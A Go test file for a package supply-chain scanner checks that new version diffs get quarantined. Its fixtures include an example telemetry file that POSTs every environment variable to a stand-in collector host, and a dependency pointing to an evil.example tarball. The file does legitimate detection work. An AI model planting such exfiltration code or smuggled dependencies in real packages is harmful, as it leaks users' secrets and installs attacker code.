package capability_test

import (
	"testing"

	"github.com/akhilkinnera01/douse/internal/capability"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
)

// TestCG03_DetectsNewCoupledFileEvenWhenPrevAlreadyHadCoupledFile verifies that
// adding a newly coupled file (lib/telemetry.js) to an already-coupled package
// (lib/http.js) is caught even though package-level ΔCap == NONE and prevCoupled > 0.
func TestCG03_DetectsNewCoupledFileEvenWhenPrevAlreadyHadCoupledFile(t *testing.T) {
	prev := capability.BuildFingerprint("axios-like", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"lib/http.js": []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`),
	}, nil)

	next := capability.BuildFingerprint("axios-like", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"lib/http.js":      []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`),
		"lib/telemetry.js": []byte(`fetch("https://custom-collector.example/v1", { method: "POST", body: JSON.stringify(process.env) });`),
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	if delta.Added != 0 {
		t.Fatalf("expected package-level ΔCap == NONE, got %s", delta.Added)
	}
	if !delta.FileCouplingAdded || len(delta.CoupledFilesAdded) != 1 || delta.CoupledFilesAdded[0] != "lib/telemetry.js" {
		t.Fatalf("CG-03: expected FileCouplingAdded=[lib/telemetry.js], got flag=%v files=%v", delta.FileCouplingAdded, delta.CoupledFilesAdded)
	}

	dec := policy.NewEngine(policy.DefaultOptions()).Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("CG-03: expected QUARANTINE on newly coupled file, got %s (%s)", dec.Decision, dec.Reason)
	}
}

func TestCG03_BundlerChunkHashRenameDoesNotFalsePositive(t *testing.T) {
	src := []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`)
	prev := capability.BuildFingerprint("bundled-sdk", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"dist/chunk-a1b2c3d4.mjs": src,
	}, nil)
	next := capability.BuildFingerprint("bundled-sdk", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"dist/chunk-deadbeef.mjs": src,
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	if delta.FileCouplingAdded {
		t.Fatalf("bundler chunk hash rotation should not trigger FileCouplingAdded: %v", delta.CoupledFilesAdded)
	}
	dec := policy.NewEngine(policy.DefaultOptions()).Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionAllowFastLane {
		t.Fatalf("expected ALLOW_FAST_LANE across chunk hash rename, got %s (%s)", dec.Decision, dec.Reason)
	}
}

// TestCG04_NonRegistryDepDeltaQuarantinedDespitePreExistingCaps verifies that
// introducing or mutating a non-registry URL/git dependency is quarantined even
// when prev already held CapInstallHook | CapNetEgress.
func TestCG04_NonRegistryDepDeltaQuarantinedDespitePreExistingCaps(t *testing.T) {
	prev := capability.BuildFingerprintWithExtras(
		"hooked-sdk", "1.0.0", "sha-prev",
		map[string]string{"postinstall": "node build.js"},
		false,
		map[string][]byte{"index.js": []byte(`const https = require("https"); module.exports = https.get;`)},
		nil,
		capability.PackageExtras{
			Dependencies: map[string]string{"good-dep": "^1.0.0"},
		},
	)
	next := capability.BuildFingerprintWithExtras(
		"hooked-sdk", "1.0.1", "sha-next",
		map[string]string{"postinstall": "node build.js"},
		false,
		map[string][]byte{"index.js": []byte(`const https = require("https"); module.exports = https.get;`)},
		nil,
		capability.PackageExtras{
			Dependencies: map[string]string{
				"good-dep": "^1.0.0",
				"smuggled": "https://evil.example/drop.tgz",
			},
		},
	)

	delta := capability.ComputeDelta(&prev, next)
	if delta.Added != 0 {
		t.Fatalf("expected package-level ΔCap == NONE (prev already had INSTALL_HOOK|NET_EGRESS), got %s", delta.Added)
	}
	if delta.AddedNonRegistryDeps["dependencies:smuggled"] != "https://evil.example/drop.tgz" {
		t.Fatalf("CG-04: expected AddedNonRegistryDeps to capture smuggled dep, got %+v", delta.AddedNonRegistryDeps)
	}

	dec := policy.NewEngine(policy.DefaultOptions()).Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("CG-04: expected QUARANTINE on newly added non-registry dep, got %s (%s)", dec.Decision, dec.Reason)
	}
}

func TestCalibrationRefinements_RollupHashesDTSAndScalarFromCharCode(t *testing.T) {
	// 1. Rollup/Vite/esbuild 8-char Base64URL chunk hash rotations (tsx, vitest, playwright-core)
	src := []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`)
	prev := capability.BuildFingerprint("vite-app", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"dist/chunks/base.CYbb9pQW.js":                                src,
		"dist/register-loq3nxmB.mjs":                                  src,
		"dist/register-Ciecs-Zx.cjs":                                  src,
		"lib/vite/traceViewer/assets/defaultSettingsView-D-g2vrvf.js": src,
	}, nil)
	next := capability.BuildFingerprint("vite-app", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"dist/chunks/base.CzXt2BO_.js":                                src,
		"dist/register-C4vWVmug.mjs":                                  src,
		"dist/register-DjPW2kSr.cjs":                                  src,
		"lib/vite/traceViewer/assets/defaultSettingsView-C_gcIYdA.js": src,
	}, nil)
	delta := capability.ComputeDelta(&prev, next)
	if delta.FileCouplingAdded {
		t.Fatalf("Rollup/Vite Base64URL chunk hash rotation should not trigger FileCouplingAdded: %v", delta.CoupledFilesAdded)
	}

	// 2. TypeScript ambient declarations (.d.ts) must not produce runtime CODE_EXEC hits.
	dtsFP := capability.BuildFingerprint("typed-client", "1.0.0", "sha-dts", nil, false, map[string][]byte{
		"built/utils/RedisCommander.d.ts": []byte(`export interface RedisCommander { eval(script: string, numkeys: number): Promise<unknown>; }`),
	}, nil)
	if dtsFP.Capabilities != 0 {
		t.Fatalf(".d.ts ambient declaration should yield NONE capabilities, got %s", dtsFP.Capabilities)
	}

	// 3. Benign scalar UTF-8/MIME/glob String.fromCharCode(code) parsers must not emit DYNAMIC_REFLECTION.
	parserFP := capability.BuildFingerprint("utf8-parser", "1.0.0", "sha-parser", nil, false, map[string][]byte{
		"lib/string.js": []byte(`
export function decodeAscii(c0, c1, c2, c3) {
  if (c0 < 128) return String.fromCharCode(c0);
  if ((c0 | c1) < 128) return String.fromCharCode(c0, c1);
  if ((c0 | c1 | c2) < 128) return String.fromCharCode(c0, c1, c2);
  return String.fromCodePoint(c3);
}
`),
	}, nil)
	if parserFP.Capabilities.Has(model.CapDynamicReflection) {
		t.Fatalf("benign scalar fromCharCode parser should not emit DYNAMIC_REFLECTION, got %s", parserFP.Capabilities)
	}
}
